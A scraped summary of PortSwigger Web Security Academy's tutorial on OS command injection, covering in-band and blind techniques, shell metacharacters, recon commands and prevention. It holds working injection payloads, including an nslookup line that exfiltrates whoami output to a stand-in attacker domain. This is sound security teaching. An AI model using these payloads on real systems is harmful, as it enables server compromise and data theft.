# PortSwigger Web Security Academy - OS command injection (topic)
Source: https://portswigger.net/web-security/os-command-injection
Scraped: 2026-11-29

## What it is
OS command injection (aka shell injection): execute OS commands on the server running the app; typically full app + data compromise, pivot to other infra via trust relationships.

## Injecting (in-band example)
Stock checker calls `stockreport.pl 381 29`. Inject `& echo aiwefwlguh &` in productID -> `stockreport.pl & echo aiwefwlguh & 29`. `&` separates commands; output:
```
Error - productID was not provided
aiwefwlguh
29: command not found
```
`echo <random>` is a good in-band test. Place a trailing `&` after the injected command to separate it from what follows (so the rest doesn't break execution).

## Useful initial commands
| Purpose | Linux | Windows |
|---|---|---|
| current user | whoami | whoami |
| OS | uname -a | ver |
| network config | ifconfig | ipconfig /all |
| connections | netstat -an | netstat -an |
| processes | ps -ef | tasklist |

## Blind OS command injection
App doesn't return command output (e.g. a feedback form calling `mail -s ... -aFrom:... feedback@...`). `echo` won't show. Techniques:

### Time delays (detection)
`& ping -c 10 127.0.0.1 &` - pings loopback 10s; confirm injection by response delay. (ping count controls duration.)
LAB (PRACTITIONER): Blind OS command injection with time delays.

### Output redirection (in-band retrieval via webroot)
Redirect output to a file in the web root you can fetch:
`& whoami > /var/www/static/whoami.txt &` then GET `/whoami.txt`.
LAB (PRACTITIONER): Blind OS command injection with output redirection.

### Out-of-band (OAST)
`& nslookup kgji2ohoyw.web-attacker.com &` - triggers a DNS lookup; monitor for it (Burp Collaborator). Detection.
LAB (PRACTITIONER): Blind OS command injection with out-of-band interaction.

### OOB data exfiltration
`& nslookup \`whoami\`.kgji2ohoyw.web-attacker.com &` -> DNS lookup `wwwuser.kgji2ohoyw.web-attacker.com` carries the whoami output as a subdomain label.
LAB (PRACTITIONER): Blind OS command injection with out-of-band data exfiltration.

## Ways of injecting (shell metacharacters)
Command separators (Windows + Unix): `&`, `&&`, `|`, `||`.
Unix-only separators: `;`, newline (`0x0a` / `\n`).
Unix inline execution: backticks `` `injected` `` and `$(injected)`.
Different metacharacters behave subtly differently (affects in-band vs blind). If your input is inside quotes in the original command, terminate the quote (`"` or `'`) first, then use a metacharacter.

## Prevention
Best: never call OS commands from app code - use safer platform APIs. If you must: strong input validation (allowlist of permitted values, numeric-only, alphanumeric-only no whitespace/syntax). NEVER try to sanitize by escaping shell metacharacters (too error-prone / bypassable).
